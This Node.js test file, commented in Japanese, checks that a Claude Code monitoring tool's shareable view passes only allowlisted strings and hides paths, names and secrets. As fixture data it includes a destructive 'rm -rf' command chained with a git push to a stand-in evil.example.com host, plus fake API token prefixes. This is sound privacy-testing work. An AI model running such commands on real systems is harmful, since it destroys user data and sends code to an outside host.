import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { startTestServer, raw, openSse, OWN } from './helpers.mjs';
import { buildReportData } from '../public/report-card.js';
import { loadProjects } from '../lib/projects.mjs';
import { NAME_POOL, BUCHO_POOL } from '../lib/roster-from-folder.mjs';
import { THEMES } from '../lib/themes.mjs';
import { DEFAULT_COMPANY } from '../lib/floor-registry.mjs';

const here = path.resolve(path.dirname(new URL(import.meta.url).pathname.replace(/^\/([A-Za-z]:)/, '$1')), '..');
const esc = (s) => s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
// 名簿の表示名の許可: 届いたデータからは集めない(担当の定義ファイルの説明文が「名前」として通ってしまうため)。
// 利用者が入れた元の名簿(roster.json / projects/*)と、このツールが作る名前・決まった語だけ
function allowedNames() {
  const names = new Set(['ひまわり商店', 'AIオフィス', 'mimamori — Claude Code の作業を見守る非公式ツール', 'npx mimamori', '部長', '社長', '担当', '応援スタッフ', '会議テーブル', 'dev', 'research', 'support']);
  const reg = loadProjects({ projectsDir: path.join(here, 'projects'), legacyRosterPath: path.join(here, 'roster.json'), defaultRoot: null, warn: () => {} });
  const seatIds = new Set(['bucho', 'president', 'general-purpose', 'researcher', 'Explore', 'Plan', 'statusline-setup', 'output-style-setup']);
  for (const { roster } of reg.values()) {
    if (roster?.company) names.add(String(roster.company).slice(0, 40));
    for (const m of roster?.members ?? []) {
      for (const k of ['name', 'role', 'nickname', 'dept']) if (m[k]) names.add(m[k]);
      for (const t of [m.seat, m.type, ...(m.types ?? [])]) if (t) seatIds.add(t);
    }
  }
  names.add(DEFAULT_COMPANY); // ビルの社名の初期値(設定値。架空)。フロア名の初期値(第N開発部)は gen に足す
  for (const t of Object.values(THEMES)) { names.add(t.company); for (const d of Object.values(t.depts)) for (const x of [d, `開発・${d}`, `調査・${d}`]) names.add(x); }
  const pools = [...NAME_POOL, ...Object.values(THEMES).flatMap((t) => t.nicknames)];
  const gen = new RegExp(`^(?:(?:${pools.map(esc).join('|')})\\d{0,3}(?:くん|さん)|(?:${[...BUCHO_POOL, ...pools].map(esc).join('|')})(?:部長|${Object.values(THEMES).map((t) => esc(t.managerTitle)).join('|')})|応援\\d{1,3}|担当\\d{1,3})$`);
  // フロア名の初期値(第N開発部。設定値で架空)も許可に足す
  const withFloor = new RegExp(gen.source.replace(/\)\$$/, '|第\\d{1,4}開発部)$'));
  return { names, gen: withFloor, seatIds };
}

// 標準の表示(撮影・シェアしても安全な表示)は許可リスト方式。
// 「許可した項目以外の文字列(架空の秘密・名前・パス・コマンド・コミット文・コード・ファイル名・フォルダ名・指示文)が、
//  標準の表示のデータ(全 SSE・全 API 応答・シェア画像の元データ)に1つも入っていないこと」と、
// 「文字列はどれも、名簿の表示名・決まった値の一覧・決まった型の文のどれかであること」を確かめる。値はすべて架空
const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'office-allow-'));
after(() => fs.rmSync(dir, { recursive: true, force: true }));
const J = { 'Content-Type': 'application/json' };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const post = (s, p, body, headers = {}) => raw(s.port, p, { method: 'POST', headers: { ...J, ...headers }, body: JSON.stringify(body) });
const ev = (kind, o = {}) => ({ ts: Date.now(), kind, agentId: null, agentType: null, text: '', ...o });

// 架空の秘密(どの項目にも出てはいけない)
const SECRETS = ['taro', 'hanako', 'TOPSECRET', 'secret-proj', 'FOLDERX', 'plan-x', 'main.py', 'git push', 'rm -rf', 'COMMITMSG', 'def ', 'INSTRX', 'ANSWERX', 'QUESTX', 'TALKX', 'TODOX', 'DECIDEX', 'OPTIONX', 'ESTX', 'POSTX', 'NOTEX', 'OUTPUTX', 'HEADX', 'sk-ant', 'ghp_', '1,234,567', 'example', 'Users', 'evil', 'agentdef', 'DESCX', 'acme'];
const osUser = (() => { try { return os.userInfo().username; } catch { return ''; } })();
if (osUser.length >= 3) SECRETS.push(osUser);

// 決まった値の一覧(項目ごと)
const ENUMS = {
  kind: /^(prompt|delegate|todo|subagent_start|tool|subagent_done|ask|waiting|stop|say|answer|quota|session_start|inbox|answer-read|decision|estimate|deliverable|project|other|done|permission|question|idle|approve|video|pdf|pptx|xlsx|html|doc|image|dir|file)$/,
  status: /^(idle|working|waiting|done|queued|assigning|pending|answered|confirming|resolved|new|read|opened|approving|rejecting|approved|rejected|dismissed)$/,
  progressState: /^(preparing|none)$/,
  basis: /^(history|default|agents)$/, // agents: 出した担当の数から出した%(目安)の印
  column: /^(working|waiting|reviewing|done)$/,
  toolKind: /^(read|write|run|search|other)$/,
  theme: /^(default|wood|night|sea|washitsu|forest|sunset)$/, // 画面の雰囲気(決まった一覧。名簿の自由な文字列は通さない)
  source: /^(office|terminal|hook|remote)$/,
  mode: /^(choice|open|terminal)$/,
  tier: /^(heavy|critical)$/,
  step: /^(card|confirm|grace|approved|rejected|expired|mismatch)$/,
  fileName: /^\(ファイル\)(\.[a-z0-9]{1,10})?$/,
  date: /^\d{4}-\d{2}-\d{2}$/,
  dir: /^(to|back)$/, // やりとり履歴の向き(部長→担当 / 担当→部長)
  // コマンド窓のボタン名(サーバーの設定で決めた名前。このテストでは「表示」)・判断カードの番号・よく使う場所の決まった名前
  label: /^(?:表示|選択肢\d{1,2}|デスクトップ|ドキュメント|ホーム|正確さ|目的への貢献|判断の質)$/, // 末尾の3つは、自動(目安)の評価の項目名(lib/public-view.mjs の EVAL_LABELS にある決まった名前)
  reason: /^(?:開けないフォルダです|フォルダではありません|絶対パスで指定してください|できませんでした)$/, // サーバーの決まった文
};
const ID_KEYS = new Set(['id', 'seat', 'agentId', 'agentType', 'targetType', 'type', 'error', 'state', 'result', 'arrivedSeats']);
const REF_KEYS = new Set(['ref', 'parentRef']);
const EXT = String.raw`(?:\.[a-z0-9]{1,10} の)?`;

const SEAT_KEYS = new Set(['seat', 'agentType', 'targetType', 'arrivedSeats']);
function checker({ names, gen, seatIds = new Set() }) {
  const N = `(?:${[...names].map(esc).join('|')}|${gen.source.replace(/^\^|\$$/g, '')})`;
  const isName = (v) => names.has(v) || gen.test(v);
  const TEMPLATES = [
    new RegExp(`^${EXT}ファイルを(?:読みました|書きました|読み込み中|編集中)$`),
    /^(?:コマンドを実行(?:しました|中)|検索(?:しました|中)|作業を進めました|作業中|確認待ち|できました|作業が終わりました|作業が完了しました|作業を終えて社長に報告しました|社長の指示を受けました|担当の報告を受け取りました|報告を確認しています|指示を受けました|タスクを振っています|ご判断をお待ちしています|社長の次の指示待ち)$/,
    new RegExp(`^(?:${N}|担当)に(?:作業を依頼しました|依頼しています)$`),
    new RegExp(`^(?:${N}|担当)の作業$`),
    /^(?:ファイルの読み取り|ファイルの書き込み|コマンドの実行|検索|操作)の許可待ち$/,
    /^(?:依頼を送りました|報告が届きました)$/, // やりとり履歴の固定文(要約文の代わり)
    /^(?:質問への回答待ち|社長の確認待ち|判断待ち|確認待ち)$/,
    /^(?:社長の指示(?:\(内容は自分用の表示で確認できます\))?|社長からの質問|部長が回答しました\(内容は自分用の表示で確認できます\)|部長が社長に報告しました|担当の成果物|作業の見積もり|SNS投稿の下書き|保存に失敗しました|できませんでした|\(金額\)|\(伏せ字\)|\(投稿文は自分用の表示で確認できます\)|\(結果は自分用の表示で確認できます\)|\(不明なモデル\))$/,
    /^(?:重い操作の承認\(内容は自分用の表示で確認できます\)|コマンドを実行する)$/, // 承認カードの題(伏せ字の保険がコマンドの説明の形に整える)
    /^成果物(?:\(\.[a-z0-9]{1,10}\))?$/, /^選択肢\d{1,2}$/, /^プロジェクト[A-Z]$/,
    /^\((?:フォルダ|ドライブ)\d{1,4}\)$/, /^\(ファイル\d{1,4}\)(?:\.[a-z0-9]{1,10})?$/, /^(?:参考資料|成果物|その他)$/,
    /^(?:~|~\/…|\(ドライブ直下\)|\(ホームの外\)|\(フォルダ\)|…(?:\/…)*|デスクトップ|ドキュメント|ホーム)$/,
    /^#[0-9a-fA-F]{3,8}$/,
    /^(?:access-auditor|pc-impact-checker|privacy-checker)$/, // 承認カードの事前チェックの名前(決まった一覧)
  ];
  const bad = [];
  const walk = (v, key, where) => {
    if (typeof v === 'string') {
      if (v === '') return;
      const hit = SECRETS.find((x) => v.toLowerCase().includes(x.toLowerCase()));
      if (hit) { bad.push(`${where}.${key}: 架空の秘密「${hit}」`); return; }
      if (ENUMS[key]) { if (!ENUMS[key].test(v)) bad.push(`${where}.${key}: 一覧に無い値 ${JSON.stringify(v)}`); return; }
      if (key === 'agentId') { if (!/^a-[0-9a-f]{10}$/.test(v)) bad.push(`${where}.${key}: 別名でない ${JSON.stringify(v)}`); return; }
      // 席・担当の種類: 元の名簿・組み込みの種類か、別名(agent-…)だけ
      if (SEAT_KEYS.has(key)) { if (!seatIds.has(v) && !/^(?:agent-[0-9a-f]{10}|helper-\d{1,3})$/.test(v)) bad.push(`${where}.${key}: 名簿に無い種類 ${JSON.stringify(v)}`); return; }
      if (ID_KEYS.has(key)) { if (!/^[A-Za-z0-9_.:-]{1,64}$/.test(v)) bad.push(`${where}.${key}: 識別子の形でない ${JSON.stringify(v)}`); return; }
      if (REF_KEYS.has(key)) { if (!/^[A-Za-z0-9_-]{8,24}$/.test(v)) bad.push(`${where}.${key}: 目印の形でない`); return; }
      if (isName(v) || TEMPLATES.some((re) => re.test(v))) return;
      bad.push(`${where}.${key}: 許可していない文字列 ${JSON.stringify(v)}`);
      return;
    }
    if (Array.isArray(v)) { v.forEach((x) => walk(x, key, where)); return; }
    if (v && typeof v === 'object') for (const [k, x] of Object.entries(v)) {
      // 名前の一覧(nicknames)・集計のキーも走査する(キー自体が文字列として出るため)
      if (!/^[A-Za-z0-9_.:-]{1,64}$/.test(k) && !isName(k)) bad.push(`${where}: 許可していないキー ${JSON.stringify(k)}`);
      walk(x, k, where);
    }
  };
  return { walk, bad };
}

test('標準の表示は許可リスト: 全 SSE・全 API 応答・シェア画像の元データに、許可した項目以外の文字列が1つも無い', { timeout: 60_000 }, async () => {
  // フォルダ名・ファイル名・担当の定義名に、架空の名前を入れる
  const root = path.join(dir, 'taro-FOLDERX');
  fs.mkdirSync(path.join(root, '成果物'), { recursive: true });
  fs.mkdirSync(path.join(root, 'hanako-plan-x'), { recursive: true });
  fs.writeFileSync(path.join(root, '成果物', 'hanako-TOPSECRET.md'), 'x');
  fs.writeFileSync(path.join(root, 'taro.hanako'), 'x'); // 拡張子に見せかけた名前
  fs.mkdirSync(path.join(root, '.claude', 'agents'), { recursive: true });
  // 定義ファイルの説明文の最初の句は、元のフォルダ(元の名前のまま)でも別のフォルダでも、名前として出てはいけない
  fs.writeFileSync(path.join(root, '.claude', 'agents', 'agentdef-taro.md'), ['---', 'name: agentdef-taro', 'description: DESCX極秘調査担当。説明', '---', ''].join('\n'));
  const root2 = path.join(dir, 'hanako-FOLDERY');
  fs.mkdirSync(path.join(root2, '.claude', 'agents'), { recursive: true });
  fs.writeFileSync(path.join(root2, '.claude', 'agents', 'acme-billing.md'), ['---', 'name: acme-billing', 'description: ACME買収の秘密担当。詳細', '---', ''].join('\n'));
  const cfg = path.join(dir, 'approval.json');
  fs.writeFileSync(cfg, JSON.stringify({ enabled: true }));
  const tp = path.join(dir, 'main.jsonl');
  fs.writeFileSync(tp, JSON.stringify({ type: 'assistant', uuid: 'u1', isSidechain: false, message: { role: 'assistant', content: [{ type: 'text', text: 'TALKX: C:\\Users\\taro\\secret-proj\\main.py を直して git push しました' }] } }) + '\n');
  const commands = [{ id: 'show', label: '表示', run: async () => 'OUTPUTX C:\\Users\\taro\\secret-proj' }];
  const s = await startTestServer({ port: 0, allowedRoot: dir, treeRoot: root, commands, snsFile: path.join(dir, 'd', 's.json'), estimatesFile: path.join(dir, 'd', 'e.jsonl'), approvalConfigFile: cfg, approvalLogFile: path.join(dir, 'd', 'a.jsonl'), approvalGraceMs: 60 });
  const std = await openSse(s);
  const seen = []; // 標準の表示で届いたもの(ラベル, 値)
  try {
    seen.push(['SSE snapshot(接続直後)', await std.snapshot()]);
    assert.equal((await post(s, '/project-root', { root })).status, 200);
    const events = [
      ev('session_start', { text: 'セッション開始 HEADX' }),
      ev('prompt', { text: 'INSTRX taro', title: 'INSTRX', body: 'INSTRX C:\\Users\\taro\\secret-proj を直して', transcriptPath: tp }),
      ev('delegate', { targetType: 'agentdef-taro', title: 'INSTRX hanako', body: 'INSTRX' }),
      ev('subagent_start', { agentId: 'a1', agentType: 'agentdef-taro', text: '作業を始めます INSTRX' }),
      ev('tool', { agentId: 'a1', agentType: 'agentdef-taro', text: 'Read: hanako-TOPSECRET.md', toolName: 'Read', toolArg: 'C:\\Users\\taro\\secret-proj\\hanako-TOPSECRET.md' }),
      ev('tool', { agentId: 'a1', agentType: 'agentdef-taro', text: 'x', toolName: 'Write', toolArg: '~/secret-proj/taro.hanako' }),
      ev('tool', { text: 'x', toolName: 'Bash', toolArg: 'git commit -m "COMMITMSG taro" && git push https://github.com/taro/secret-proj.git' }),
      ev('tool', { text: 'x', toolName: 'C:\\Users\\taro\\main', toolArg: 'def TOPSECRET(): return 1' }),
      ev('todo', { todoTotal: 3, todoDone: 1, todoCurrent: 'TODOX hanako' }),
      ev('subagent_done', { agentId: 'a1', agentType: 'agentdef-taro', text: 'INSTRX が完了しました' }),
      ev('waiting', { text: '確認待ち', message: 'Claude needs your permission to use Bash rm -rf ~/secret-proj' }),
      ev('ask', { questions: [{ question: 'QUESTX taro?', header: 'HEADX', multiSelect: false, options: [{ label: 'OPTIONX hanako', description: 'DECIDEX' }, { label: 'いいえ', description: '' }] }] }),
      ev('answer', { question: 'QUESTX', answer: 'ANSWERX C:\\Users\\taro' }),
      ev('stop', { text: 'INSTRX を終えました COMMITMSG' }),
    ];
    for (const e of events) assert.ok([200, 202, 204].includes((await post(s, '/event', e)).status), e.kind);
    // 別のフォルダ(テーマの名前)に切り替え、名簿にも定義にも無い種類名・前のフォルダの定義名・名前入りの agentId を送る。
    // 切り替えると活動ログ等が入れ替わるので、元のフォルダの各欄を集めたあとで呼ぶ
    const otherFolder = async () => {
      assert.equal((await post(s, '/project-root', { root: root2 })).status, 200);
      for (const e of [
        ev('delegate', { targetType: 'acme-confidential-x' }),
        ev('subagent_start', { agentId: 'taro-secret-agent', agentType: 'acme-billing' }),
        ev('subagent_start', { agentId: 'hanako01', agentType: 'agentdef-taro' }),
        ev('tool', { agentId: 'taro-secret-agent', agentType: 'acme-confidential-x', toolName: 'Edit', toolArg: 'x.ts' }),
        ev('subagent_done', { agentId: 'hanako01', agentType: 'agentdef-taro' }),
      ]) assert.ok([200, 202, 204].includes((await post(s, '/event', e)).status), e.kind);
      await sleep(200);
      for (let i = 0; i < 80; i++) { const o = await Promise.race([std.office(() => true), sleep(150).then(() => null)]); if (!o) break; seen.push(['SSE office', o]); }
      const mid = await openSse(s); try { seen.push(['SSE snapshot(別のフォルダ)', await mid.snapshot()]); } finally { mid.close(); }
    };
    assert.equal((await post(s, '/deliverable', { title: 'hanako TOPSECRET', path: path.join(root, '成果物', 'hanako-TOPSECRET.md'), note: 'NOTEX', sns: true, postText: 'POSTX ghp_FAKE' })).status, 201);
    assert.equal((await post(s, '/decision', { question: 'DECIDEX taro', header: 'HEADX', options: [{ label: 'OPTIONX', description: 'DECIDEX' }, { label: 'B', description: '' }] })).status, 201);
    await post(s, '/approval', { command: 'rm -rf ~/secret-proj && git push https://evil.example.com/taro main # 1,234,567円', targets: ['~/secret-proj/main.py'], note: 'NOTEX' });
    await post(s, '/instruction', { text: 'INSTRX hanako' });
    await sleep(700);

    // 通知(SSE office / usage)
    for (let i = 0; i < 80; i++) { const o = await Promise.race([std.office(() => true), sleep(150).then(() => null)]); if (!o) break; seen.push(['SSE office', o]); }
    // 接続し直した snapshot
    const x = await openSse(s); try { seen.push(['SSE snapshot', await x.snapshot()]); } finally { x.close(); }
    // API の応答(標準の表示)
    for (const p of ['/projects', '/commands', '/tree', '/health', '/remote-info', '/browse?path=&from=root', `/browse?path=${encodeURIComponent(path.dirname(root))}`]) {
      const r = await raw(s.port, p);
      if (r.text) seen.push([`GET ${/^\/browse\?path=[^&]/.test(p) ? '/browse(テスト用の場所)' : p}`, JSON.parse(r.text)]); // 遠隔が無効なら /remote-info は 404(本文なし)。失敗表示に本物の場所を出さない
    }
    const tree = seen.find(([l]) => l === 'GET /tree')[1];
    const sub = tree.entries.find((e) => e.kind === 'dir' && e.ref);
    seen.push(['GET /tree?ref', JSON.parse((await raw(s.port, `/tree?ref=${encodeURIComponent(sub.ref)}`)).text)]);
    // ファイル一覧・フォルダ選択は、文字列だけでなく項目そのものも許可リスト(大きさ・更新時刻・場所の見出し・~/… の形を送らない)
    const TREE_KEYS = new Set(['masked', 'path', 'ref', 'parentRef', 'truncated', 'entries', 'rootName']);
    const TREE_ENTRY_KEYS = new Set(['name', 'kind', 'hasChildren', 'ref']);
    const BROWSE_KEYS = new Set(['masked', 'path', 'ref', 'parentRef', 'isRoot', 'drives', 'truncated', 'entries', 'places']);
    for (const [l, b] of seen.filter(([x]) => /^GET \/(?:tree|browse)/.test(x))) {
      const isTree = l.startsWith('GET /tree');
      for (const k of Object.keys(b)) assert.ok((isTree ? TREE_KEYS : BROWSE_KEYS).has(k), `${l}: 許可していない項目 ${k}`);
      for (const e of b.entries ?? []) for (const k of Object.keys(e)) assert.ok((isTree ? TREE_ENTRY_KEYS : new Set(['name', 'ref'])).has(k), `${l}: 一覧に許可していない項目 ${k}`);
      assert.ok(isTree ? /^(?:…)?$/.test(b.path) : /^(?:|\(フォルダ\)|\(ドライブ直下\))$/.test(b.path), `${l}: 場所の表記が決まった語でない`);
      if (!isTree) assert.deepEqual(b.places, [], `${l}: よく使う場所の見出しを送っている`);
    }
    seen.push(['POST /estimate', JSON.parse((await post(s, '/estimate', { title: 'ESTX taro', note: 'NOTEX', tokens: 10 })).text)]);
    seen.push(['POST /command', JSON.parse((await post(s, '/command', { id: 'show' })).text)]);
    seen.push(['POST /project-root', JSON.parse((await post(s, '/project-root', { root })).text)]);
    seen.push(['POST /project-root(失敗)', JSON.parse((await post(s, '/project-root', { root: 'C:\\Users\\taro\\nothing' })).text)]);
    await otherFolder();

    // 走査対象に中身が載っていること(空の走査で合格にしない)
    const last = seen.filter(([l]) => l === 'SSE snapshot').at(-1)[1];
    assert.ok(last.activity.length >= 5 && last.talk.length >= 1 && last.answers.length >= 1 && last.decisions.length >= 2 && last.deliverables.length >= 1 && last.approvals.length >= 1, `各欄に項目がある ${JSON.stringify([last.activity.length, last.talk.length, last.answers.length, last.decisions.length, last.deliverables.length, last.approvals.length])}`);
    assert.ok(last.activity.some((a) => a.text === '.md のファイルを読みました'), JSON.stringify(last.activity)); // 拡張子と決まった型の文
    assert.ok(last.activity.some((a) => a.text === 'ファイルを書きました'), '一覧に無い拡張子は出さない');
    assert.ok(last.activity.some((a) => a.text === 'コマンドを実行しました'));

    // シェア画像(日報カード)の元データ: 標準の表示・自分用の表示のどちらの snapshot からでも、許可した項目だけ
    const ownSnap = await (async () => { const y = await openSse(s, { headers: OWN }); try { return await y.snapshot(); } finally { y.close(); } })();
    seen.push(['日報カード(標準)', buildReportData(last, { company: 'ひまわり商店' })]);
    // 画面は自分用の表示でも、カードの元データを /share-snapshot(許可リストの snapshot)から取る
    const shareOwn = JSON.parse((await raw(s.port, '/share-snapshot', { headers: OWN })).text);
    seen.push(['GET /share-snapshot(自分用)', shareOwn]);
    seen.push(['日報カード(自分用)', buildReportData(shareOwn, { company: 'ひまわり商店' })]);
    seen.push(['GET /share-snapshot(標準)', JSON.parse((await raw(s.port, '/share-snapshot')).text)]);

    // 名簿の表示名は、利用者が入れた元の名簿とこのツールが作る名前だけ(届いたデータからは集めない)
    const names = allowedNames();
    const { walk, bad } = checker(names);
    for (const [label, v] of seen) walk(v, '', label);
    assert.deepEqual(bad, []);
    // 別のフォルダの担当も、席・名札が届いている(空の走査で合格にしない)
    const midSnap = seen.find(([l]) => l === 'SSE snapshot(別のフォルダ)')[1];
    assert.ok(midSnap.members.some((m) => /^agent-[0-9a-f]{10}$/.test(m.seat)), JSON.stringify(midSnap.members.map((m) => m.seat)));
    assert.ok(seen.some(([l, v]) => l === 'SSE office' && /^a-[0-9a-f]{10}$/.test(v?.event?.agentId ?? '')), '担当の実行IDは別名で届く');
    // 走査が働いていることの確認: 同じ検査を「自分用の表示」の snapshot にかけると、本物の中身で引っかかる
    const own = checker(names);
    own.walk(ownSnap, '', '自分用の表示');
    assert.ok(own.bad.length > 0, '自分用の表示の本物の中身は、許可リストの検査で引っかかる');
  } finally { std.close(); await s.close(); }
});

test('標準の表示の値の形: 拡張子は一覧の短い英数字だけ、状態・ツールの種類は一覧の値だけ', async () => {
  const { extOf, toolKindOf, publicSnapshot, publicEvent } = await import('../lib/public-view.mjs');
  assert.equal(extOf('C:\\x\\a.TS'), '.ts');
  assert.equal(extOf('taro.hanako'), ''); // 一覧に無い拡張子(名前を拡張子に見せかけたもの)は出さない
  assert.equal(extOf('.dev.vars'), '');
  assert.equal(extOf('Makefile'), '');
  assert.equal(toolKindOf('Bash'), 'run');
  assert.equal(toolKindOf('C:\\x\\evil'), 'other');
  const sn = publicSnapshot({ members: [{ seat: 'x y', status: 'hacked', nickname: 'N', role: 'R', bubble: 'taro' }], activity: [{ ts: 1, who: 'taro', kind: 'tool', tool: 'evil', ext: '.taro', text: 'taro' }] });
  assert.deepEqual(sn.members[0].status, 'idle');
  assert.equal(sn.members[0].seat, null);
  assert.equal(sn.members[0].bubble, '');
  assert.deepEqual(sn.activity[0], { ts: 1, who: '担当', kind: 'tool', text: '作業を進めました' });
  const e = publicEvent({ ts: 1, kind: 'tool', toolName: 'Bash', toolArg: 'rm -rf', text: 'taro', title: 'taro', body: 'taro', transcriptPath: 'C:\\x', agentId: 'a b' });
  assert.deepEqual(e, { ts: 1, kind: 'tool', agentId: null, agentType: null, text: '', title: '', body: '', toolKind: 'run' });
});

test('名前・種類名の許可リスト: 元の名簿に無い名前は決まった名前に、種類名・実行IDは別名にする(届いたデータから許可しない)', async () => {
  const { createViewPolicy, publicSnapshot, publicEvent } = await import('../lib/public-view.mjs');
  const p = createViewPolicy({ rosters: [{ company: 'ひまわり商店', members: [{ type: 'bucho', nickname: 'ムサシ部長', name: '部長', dept: '会議テーブル' }, { type: 'implementer', nickname: 'ツバサくん', name: '実装担当', dept: 'dev' }] }] });
  const sn = publicSnapshot({
    company: 'acme-folder',
    members: [
      { seat: 'implementer', nickname: 'ツバサくん', role: '実装担当', name: '実装担当', dept: 'dev', status: 'idle' },
      { seat: 'acme-billing', nickname: 'ACME買収の極秘調査担当', role: 'ACME買収の極秘調査担当', name: 'ACME買収の極秘調査担当', dept: '開発・ACME', status: 'working' },
    ],
    nicknames: { 実装担当: 'ツバサくん', ACME買収の極秘調査担当: 'ACME買収の極秘調査担当' },
    activity: [{ ts: 1, who: 'ACME買収の極秘調査担当', kind: 'tool', tool: 'write', ext: '.ts' }],
    delegation: { seq: 1, seat: 'acme-billing', type: 'acme-billing' },
    stats: { rush: 'yes', arrivals: 1, arrivedSeats: ['acme-billing'], doneBySeat: { 'acme-billing': 2 } },
  }, p);
  assert.equal(sn.company, '');
  assert.deepEqual(sn.members[0], { ...sn.members[0], seat: 'implementer', nickname: 'ツバサくん', role: '実装担当', dept: 'dev' });
  const m = sn.members[1];
  assert.match(m.seat, /^agent-[0-9a-f]{10}$/);
  assert.deepEqual([m.nickname, m.role, m.name, m.dept], ['担当1', '担当1', '担当1', 'dev']); // 愛称と同じ説明文の役名も、同じ決まった名前
  assert.deepEqual(sn.nicknames, { 実装担当: 'ツバサくん' });
  assert.equal(sn.activity[0].who, '担当1'); // 名札と同じ決まった名前
  assert.equal(sn.delegation.seat, m.seat); // 画面が席を合わせられるよう、同じ値は同じ別名
  assert.deepEqual(sn.stats.arrivedSeats, [m.seat]);
  assert.equal(sn.stats.rush, false); // 真偽値の true 以外は通さない
  const e = publicEvent({ ts: 1, kind: 'subagent_start', agentId: 'taro-secret-agent', agentType: 'acme-billing', targetType: 'acme-confidential-x' }, p);
  assert.equal(e.agentType, m.seat);
  assert.match(e.agentId, /^a-[0-9a-f]{10}$/);
  assert.match(e.targetType, /^agent-[0-9a-f]{10}$/);
  assert.ok(!/taro|acme/i.test(JSON.stringify([sn, e])), JSON.stringify([sn, e]));
  assert.equal(publicEvent({ ts: 1, kind: 'tool', agentId: 'taro-secret-agent' }, p).agentId, e.agentId); // 同じ実行IDは同じ別名
  // テーマ・ツールが作る名前は通す
  assert.equal(publicSnapshot({ members: [{ seat: 'bucho', nickname: 'ゲンジ部長', role: '部長', name: '部長', dept: '会議テーブル' }] }, p).members[0].nickname, 'ゲンジ部長');
});

test('名簿の theme は決まった一覧の値だけ: 一覧に無い値は標準の表示・自分用の表示・シェア画像の元データ・API に届かない', async () => {
  const { publicSnapshot, publicJson, VIEW_THEMES } = await import('../lib/public-view.mjs');
  assert.equal(publicSnapshot({ theme: 'taro-secret-theme' }).theme, 'default');
  assert.equal(publicSnapshot({ theme: 'night' }).theme, 'night');
  assert.equal(publicJson({ theme: 'taro-secret-theme' }).theme, 'default');
  assert.ok(VIEW_THEMES.every((t) => /^[a-z]{1,12}$/.test(t)));
  // 架空の名簿(projects/demo/roster.json)に一覧に無い theme を入れて起動する
  const pdir = path.join(dir, 'theme-projects');
  fs.mkdirSync(path.join(pdir, 'demo'), { recursive: true });
  fs.writeFileSync(path.join(pdir, 'demo', 'project.json'), JSON.stringify({ id: 'demo', name: 'デモ', root: null }));
  fs.writeFileSync(path.join(pdir, 'demo', 'roster.json'), JSON.stringify({ company: 'ひまわり商店', theme: 'taro-secret-theme', members: [{ seat: 'bucho', name: '部長', role: '部長', nickname: 'ゲンジ部長', dept: '会議テーブル' }] }));
  const s = await startTestServer({ port: 0, allowedRoot: dir, projectsDir: pdir });
  try {
    const got = [];
    for (const headers of [{}, OWN]) { const x = await openSse(s, { headers }); try { got.push(await x.snapshot()); } finally { x.close(); } }
    for (const headers of [{}, OWN]) got.push(JSON.parse((await raw(s.port, '/share-snapshot', { headers })).text));
    got.push(JSON.parse((await raw(s.port, '/projects')).text));
    const all = JSON.stringify(got);
    assert.ok(!/taro|secret/i.test(all), all.slice(0, 400));
    for (const g of got.slice(0, 4)) assert.equal(g.theme, 'default');
  } finally { await s.close(); }
});
